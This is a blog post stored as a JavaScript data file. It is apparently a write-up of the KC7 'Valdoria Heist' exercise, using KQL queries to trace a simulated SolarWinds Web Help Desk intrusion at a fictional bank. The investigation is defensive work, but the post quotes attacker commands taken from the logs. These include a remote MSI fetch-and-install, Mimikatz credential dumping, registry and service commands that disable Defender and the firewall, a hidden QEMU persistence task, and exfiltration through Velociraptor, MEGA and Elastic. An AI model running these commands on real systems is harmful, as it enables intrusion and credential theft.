window.PL1_POSTS.push({
  slug: "bank-of-valdoria-heist-writeup",
  title: "Reconstructing the SolarWinds WHD multi-stage intrusion",
  subtitle: "Working cold inside a 6.9M row KC7 dataset: digging past broken alert templates and background noise to trace a SolarWinds Web Help Desk breach.",
  date: "2026-05-11",
  readTime: "17 min read",
  category: ["KC7", "WRITE-UP"],
  mitre: ["T1190", "T1003.001", "T1562.004", "T1564.006", "T1219", "T1567.002"],
  summary: "Tracing an unauthenticated SolarWinds Web Help Desk exploit through PsExec lateral movement, Velociraptor C2, hidden QEMU Linux VM persistence, and multi-channel financial credential exfiltration.",
  sections: [
    {
      id: "starting-cold",
      heading: "Starting cold in 6.9M rows",
      blocks: [
        {
          type: "p",
          text: "KC7's **The Valdoria Heist** drops you into the `BankOfValdoria` database covering 150 employees, 15 servers, and 151 workstations, with no initial threat brief."
        },
        {
          type: "p",
          text: "Whenever I open an unguided dataset like this, I map out the tables and row counts first (16 tables, nearly 7M rows, with 5.6M in `NetworkFlow` alone) and check `SecurityAlerts` before touching `ProcessEvents`."
        },
        {
          type: "code",
          language: "kql",
          title: "01_inventory_alerts_and_lsass_pivot.kql",
          code: `// Inventory tables and row counts
search * | summarize count() by $table

// Check EDR detections
SecurityAlerts
| project timestamp, alert_type, severity, description, indicators
| order by timestamp asc

// Resolve the broken {{hostname}} template via exact filename match
FileCreationEvents
| where filename == "lsass.dmp"
| project creation_time, hostname, username, process_name, path, sha256
| order by creation_time asc`
        },
        {
          type: "p",
          text: "`SecurityAlerts` only has 4 High-severity alerts (`2026-01-11 14:35:33Z`, `2026-01-12 10:34:15Z`, `2026-01-13 22:56:33Z`, and `2026-01-15 10:38:18Z`), all flagging **`T1003.001`** (`OS Credential Dumping: LSASS Memory`) and `C:\\ProgramData\\lsass.dmp`. The catch is that the alert `indicators` template broke and literally says `hostname: \"{{hostname}}\"`."
        },
        {
          type: "p",
          text: "Running `FileCreationEvents | where filename has \"lsass\"` dumps 156 normal `C:\\Windows\\System32\\lsass.exe` rows, so matching `filename == \"lsass.dmp\"` exactly is much cleaner. That points right to three compromised internal servers in `bankofvaldoria.local`: **`WHD-PROD-01`** (`10.10.3.1`, first dump `2026-01-11 14:35:12Z`), **`FS-01`** (`10.10.3.3`, `2026-01-12 10:33:17Z`), and **`MON-01`** (`10.10.3.4`, `2026-01-12 16:14:06Z`)."
        }
      ]
    },
    {
      id: "cutting-through-noise",
      heading: "Cutting through noise and the unowned laptop trap",
      blocks: [
        {
          type: "p",
          text: "Before digging into process trees, I checked which tables even log those three servers (`10.10.3.1`, `10.10.3.3`, `10.10.3.4`). `Email` (6,954 rows) has 551 `SUSPICIOUS` and 358 `BLOCKED` messages, and `VPNAuthEvents` (857 rows) has 42 failed US logins, which initially looked tempting. Cross-checking both against the server IPs showed zero overlap. `FirewallEvents` (17,172 rows), `OutboundHTTPEvents` (11,100 rows), and `DnsEvents` (36,623 rows) also only cover workstation or edge traffic and have nothing for `WHD-PROD-01`, `FS-01`, or `MON-01`."
        },
        {
          type: "callout",
          variant: "warning",
          label: "NOISE TRAPS IN THIS DATASET",
          items: [
            "**The `DGN6-LAPTOP` (`username == \"-\"`) trap:** Attacker commands on the three servers run under `username == \"-\"`. Querying `ProcessEvents | where username == \"-\"` globally dumps 1,827 rows of system chatter from **`DGN6-LAPTOP`** (`10.10.16.1`), the one unowned box in `DeviceInfo` (151 devices vs. 150 `Employees`). Scoping by server hostname avoids it.",
            "**Broad `has` filters:** `filename has \"lsass\"` hits 156 `lsass.exe` rows, and `process_commandline has \"mpssvc\"` pulls over 1,000 normal `svchost.exe -k netsvcs -s MpsSvc` startups on `External-Firewall` and `Internal-Firewall`.",
            "**Background corporate chatter:** `Email` and `VPNAuthEvents` are realistic phishing and brute-force noise unrelated to the server breach."
          ]
        },
        {
          type: "p",
          text: "Filtering `ProcessEvents` (594,159 rows) to `hostname in (\"WHD-PROD-01\", \"FS-01\", \"MON-01\")` and `username in (\"-\", \"svc-monitoring\")` shrinks half a million rows down to the exact 88 attacker commands."
        }
      ]
    },
    {
      id: "initial-access-whd",
      heading: "Working backwards to initial access on SolarWinds WHD",
      blocks: [
        {
          type: "p",
          text: "Sorting those 88 events chronologically puts the earliest hit on **`WHD-PROD-01`** at `2026-01-10 09:01:07Z`: `msiexec /q /i https://files.catbox.moe/kdg9wt.msi`, which drops `C:\\Users\\Public\\tmp9fc.msi`. Since `WHD-PROD-01` is a public-facing SolarWinds Web Help Desk server, I pivoted straight to `InboundHTTPEvents` (7,438 rows) and `PassiveDns` (59 rows)."
        },
        {
          type: "p",
          text: "Searching `url has \"whd\"` in `InboundHTTPEvents` pulls too many single-visit visitors browsing `bankofvaldoria.com/whd`, so grouping by `src_ip` (`count() > 1`) separates repeat actors from normal traffic right away:"
        },
        {
          type: "code",
          language: "kql",
          title: "02_initial_access_and_auth_pivot.kql",
          code: `// Find repeat external visitors instead of matching noisy /whd URLs
InboundHTTPEvents
| summarize Cnt=count(), First=min(timestamp), Last=max(timestamp), Urls=dcount(url) by src_ip
| where Cnt > 1
| order by Cnt desc

// Trace requests from the three outlier IPs
InboundHTTPEvents
| where src_ip in ("91.192.103.48", "185.220.100.240", "162.247.74.27")
| project timestamp, method, src_ip, url, status_code, user_agent
| order by timestamp asc

// Check external and lateral logins touching the servers
AuthenticationEvents
| where src_ip in ("91.192.103.48", "185.220.100.240", "162.247.74.27")
   or username in ("svc-whd", "svc-monitoring")
| project timestamp, hostname, src_ip, username, result, description
| order by timestamp asc`
        },
        {
          type: "p",
          text: "Every legitimate visitor has `Cnt == 1`, leaving three attacker IPs (`185.220.100.240` with 28 requests, `162.247.74.27` with 18, and `91.192.103.48` with 14), all using a forged User-Agent (`Mozilla/5.0 (Windows NT 5.2; ca-ES; rv:1.9.1.20) Gecko/2022-11-01 21:40:03 Firefox/4.0`). Checking `DomainRegistrations` (`actor_id == 2`) and `PassiveDns` links those IPs to four attacker domains staged between January 7 and January 9: `files.catbox.moe`, `sfudhfhsdfiuhsdfuihs.supabase.co`, `auth.dtgkgroy.workers.dev`, and `v3-api.moomoocow.com`."
        },
        {
          type: "p",
          text: "In `InboundHTTPEvents` on `2026-01-10`, at `09:00:00Z`, `162.247.74.27` sends a typoed request to `https://whd-prod-01.bankofvaldoria.com/ap/submitTicketttt` (`200`), then fixes it 13 seconds later (`09:00:13Z`) to the real unauthenticated exploit endpoint: **`https://whd-prod-01.bankofvaldoria.com/api/submitTicket`** (`200`). Fifty-four seconds later, `msiexec` fires on `WHD-PROD-01`."
        },
        {
          type: "p",
          text: "The third query confirms direct interactive follow-up in `AuthenticationEvents` and `NetworkFlow` on port `3389`: on `2026-01-11 14:36:10Z`, **`91.192.103.48`** logs straight into `WHD-PROD-01` (`10.10.3.1`) over RDP as **`svc-whd`** (`Successful Login`)."
        }
      ]
    },
    {
      id: "evasion-lateral-persistence",
      heading: "Defense evasion, PsExec, and hidden QEMU VMs",
      blocks: [
        {
          type: "p",
          text: "Once on `WHD-PROD-01`, the actor runs the same post-exploitation sequence across `WHD-PROD-01`, `FS-01`, and `MON-01`:"
        },
        {
          type: "code",
          language: "kql",
          title: "03_post_exploitation_persistence_and_lateral.kql",
          code: `ProcessEvents
| where hostname in ("WHD-PROD-01", "FS-01", "MON-01")
| where username in ("-", "svc-monitoring")
| project timestamp, hostname, parent_process_name, process_name, process_commandline
| order by timestamp asc`
        },
        {
          type: "p",
          text: "**Double-Base64 PowerShell (`UTF-8` vs. `UTF-16LE`):** Four commands wrap Base64 inside an outer Base64 `-Command` wrapper (`[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...))` feeding `powershell.exe -ExecutionPolicy Unrestricted -encodedCommand ...`). Three inner payloads are UTF-8 discovery scripts (`Get-ComputerInfo | ConvertTo-Json -Compress`, `Get-ADcomputer -Filter *`, `Get-ADGroupMember \"Domain Admins\"`), while the fourth switches to PowerShell's standard UTF-16LE Base64 for **`Invoke-Mimikatz -Command \"privilege::debug\" \"sekurlsa::logonpasswords\"`**, alongside LSASS dumps to `C:\\ProgramData\\lsass.dmp` and `C:\\ProgramData\\credentials_export.txt`."
        },
        {
          type: "p",
          text: "**Killing Defender and the firewall driver:** Besides toggling Defender keys (`DisableAntiSpyware`, `DisableRealtimeMonitoring`, `DisableBehaviorMonitoring`), they disable the Windows Defender Firewall driver registry key (`Start = 4`) before stopping the service: `reg add \"HKLM\\\\SYSTEM\\\\CurrentControlSet\\\\Services\\\\mpssvc\" /v Start /t REG_DWORD /d 4 /f` followed by `sc stop mpssvc`. The escaped double backslashes `HKLM\\\\SYSTEM\\\\CurrentControlSet\\\\Services\\\\mpssvc` are preserved verbatim in the telemetry."
        },
        {
          type: "p",
          text: "**Lateral movement:** With harvested credentials, they pivot from `WHD-PROD-01` (`10.10.3.1`) over SMB (`445`) using **`PsExec.exe`** and **`svc-monitoring`**, hitting `FS-01` (`10.10.3.3`) on `2026-01-10 10:24:36Z` (and again on `2026-01-13`) and `MON-01` (`10.10.3.4`) on `2026-01-11 14:36:43Z`."
        },
        {
          type: "p",
          text: "**C2, tunneling, and hidden Linux QEMU VMs:** Next they silently install **Velociraptor** from `sfudhfhsdfiuhsdfuihs.supabase.co/storage/v1/object/public/image/v4.msi`, dropping `velociraptor.exe` and **`client.config.yaml`** in `C:\\Program Files\\Velociraptor\\`, along with `C:\\ProgramData\\vscode.exe` and `C:\\ProgramData\\cloudflared.exe`. On all three servers they also drop `C:\\Users\\Public\\tmp\\qemu-system-x86_64.exe` and `vault.db`, then set a nightly `21:00` `SYSTEM` scheduled task named **`TPMProfiler`** that boots a hidden Linux VM with SSH forwarded on `tcp::22022-:22`."
        }
      ]
    },
    {
      id: "financial-theft-and-exfil",
      heading: "Target discovery and three-channel exfiltration",
      blocks: [
        {
          type: "p",
          text: "On **`FS-01`**, `FileCreationEvents` shows directory inventories (`C:\\ProgramData\\file_inventory.csv`, `C:\\ProgramData\\cred_files.csv`) followed by reads in `D:\\Shares\\FinancialData\\` (`Account_Database_Export.xlsx`, `Premium_Accounts_List.xlsx`, `Client_Security_Assessments_2025.pdf`) and four files inside `D:\\Shares\\FinancialData\\Credentials\\`: `Wire_Transfer_Credentials.xlsx`, `CoreBanking_Admin_Passwords.docx`, `OnlineBanking_Portal_Admins.xlsx`, and **`SWIFT_Operator_Credentials.txt`**."
        },
        {
          type: "code",
          language: "kql",
          title: "04_credential_staging_and_exfiltration.kql",
          code: `// Staged archives and credential file activity on FS-01
FileCreationEvents
| where hostname == "FS-01" and username == "-"
| project creation_time, process_name, filename, path
| order by creation_time asc

// Exfiltration commands across all 3 servers (Jan 21 - Jan 23)
ProcessEvents
| where hostname in ("WHD-PROD-01", "FS-01", "MON-01")
| where process_commandline has_any ("upload", "mega", "elastic", "Compress-Archive", "exfil_pack1")
| project timestamp, hostname, process_name, process_commandline
| order by timestamp asc`
        },
        {
          type: "p",
          text: "On `2026-01-19 19:48:37Z`, they zip `D:\\Shares\\FinancialData\\Credentials\\*` into `C:\\ProgramData\\exfil_pack1.zip` and verify its SHA-256 hash. Between `2026-01-21` and `2026-01-23`, across `WHD-PROD-01`, `FS-01`, and `MON-01`, they push the stolen data out over three redundant channels:"
        },
        {
          type: "callout",
          variant: "note",
          label: "",
          items: [
            "**Velociraptor C2 upload:** `velociraptor.exe client --config C:\\Program Files\\Velociraptor\\client.config.yaml upload --file C:\\ProgramData\\exfil_pack1.zip --name client_credentials_2026.zip`.",
            "**MEGA (`megacmd`):** Silently installs `https://mega.nz/OMEGAcmdSetup.exe` (`megacmd.exe /S`) and runs `mega-put` into remote folder **`/HelpDeskPro_Credentials/`**.",
            "**Elastic Cloud trial abuse:** Posts `Get-ComputerInfo | ConvertTo-Json -Compress` straight to an attacker-owned **`Elastic`** trial (`https://elastic-trial-83233.es.us-central1.gcp.cloud.es.io/_bulk`) using a Bearer API key."
          ]
        },
        {
          type: "p",
          text: "Every piece of this chain, from `/api/submitTicket` and `catbox.moe`/`supabase.co` MSI staging to `mpssvc` tampering, Velociraptor (`client.config.yaml`), VS Code + `cloudflared`, nightly QEMU VMs (`TPMProfiler`), `megacmd`, and Elastic trial abuse, maps straight onto Microsoft Threat Intelligence's February 2026 advisory: **`Analysis of active exploitation of SolarWinds Web Help Desk`**."
        }
      ]
    },
    {
      id: "artifacts-and-detections",
      heading: "IOCs and detection notes",
      blocks: [
        {
          type: "table",
          headers: ["Artifact / Pivot", "Where it appeared", "Value"],
          rows: [
            ["Initial exploit URL", "`InboundHTTPEvents` (`162.247.74.27`)", "`https://whd-prod-01.bankofvaldoria.com/api/submitTicket`"],
            ["Direct external RDP IP", "`AuthenticationEvents` / `NetworkFlow` (`svc-whd` -> `3389`)", "`91.192.103.48`"],
            ["EDR alert technique", "`SecurityAlerts` (`lsass.dmp`)", "`T1003.001`"],
            ["Disabled firewall driver key", "`ProcessEvents` (`reg add ... /v Start /d 4`)", "`HKLM\\\\SYSTEM\\\\CurrentControlSet\\\\Services\\\\mpssvc`"],
            ["Lateral movement account", "`ProcessEvents` (`PsExec.exe` to `10.10.3.3` / `10.10.3.4`)", "`svc-monitoring`"],
            ["Hidden Linux VM task", "`ProcessEvents` (`qemu-system-x86_64.exe` at `21:00`)", "`TPMProfiler`"],
            ["Velociraptor config", "`ProcessEvents` (`velociraptor.exe client --config ...`)", "`client.config.yaml`"],
            ["High-value banking target", "`FileCreationEvents` on `FS-01`", "`SWIFT_Operator_Credentials.txt`"],
            ["MEGA upload folder", "`ProcessEvents` (`mega-put ... /HelpDeskPro_Credentials/`)", "`HelpDeskPro_Credentials`"],
            ["Abused cloud SIEM", "`ProcessEvents` (`Invoke-RestMethod` to `*.es.*.cloud.es.io/_bulk`)", "`Elastic`"]
          ]
        },
        {
          type: "p",
          text: "On the detection side, four high-signal hunts fall straight out of this case: `msiexec` fetching remote `http://` or `https://` packages (especially `catbox.moe` and `supabase.co`), `reg.exe` setting `Services\\mpssvc` `Start = 4` near `sc stop mpssvc`, `qemu-system-*.exe` or `hostfwd=tcp::` scheduled tasks running out of public folders, and internal servers making outbound requests to `mega.nz`, `velociraptor.exe ... upload`, or `*.cloud.es.io/_bulk`."
        },
        {
          type: "p",
          text: "Less than 0.1% cleared this `Don't Bother` track, yet here we are :-)"
        },
        {
          type: "image",
          src: "images/valdoria_badge.png",
          alt: "KC7 Valdoria Advanced Analyst badge"
        }
      ]
    }
  ]
});
